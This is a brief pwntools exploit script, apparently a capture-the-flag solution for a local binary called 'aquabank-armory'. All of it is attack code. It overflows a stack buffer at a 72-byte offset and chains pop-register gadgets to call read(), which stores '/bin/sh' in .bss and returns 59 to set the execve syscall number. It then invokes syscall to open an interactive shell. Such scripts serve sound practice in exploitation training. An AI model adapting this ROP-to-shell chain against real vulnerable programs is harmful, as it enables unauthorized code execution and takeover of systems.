#!/usr/bin/env python3 
from pwn import *
context.binary=elf=ELF("./aquabank-armory",checksec=False)

p = process(elf.path)

offset = 72 
ret = 0x000000000040101a

p.recvuntil(b"[armory] Storeroom open -- pick your weapons:\n")

payload = flat(
    b"A" * offset,
    p64(elf.sym.pop_rdi_ret),p64(0),
    p64(elf.sym.pop_rsi_ret),p64(elf.bss()),
    p64(elf.sym.pop_rdx_ret),p64(59),
    p64(elf.sym.read),

    p64(elf.sym.pop_rdi_ret),p64(elf.bss()),
    p64(elf.sym.pop_rsi_ret),p64(0),
    p64(elf.sym.pop_rdx_ret),p64(0),
    p64(elf.sym.syscall_ret)
)
p.send(payload)
p.send(b"/bin/sh\x00" + b"A" * (59-len("/bin/sh\x00"))) 
p.interactive()

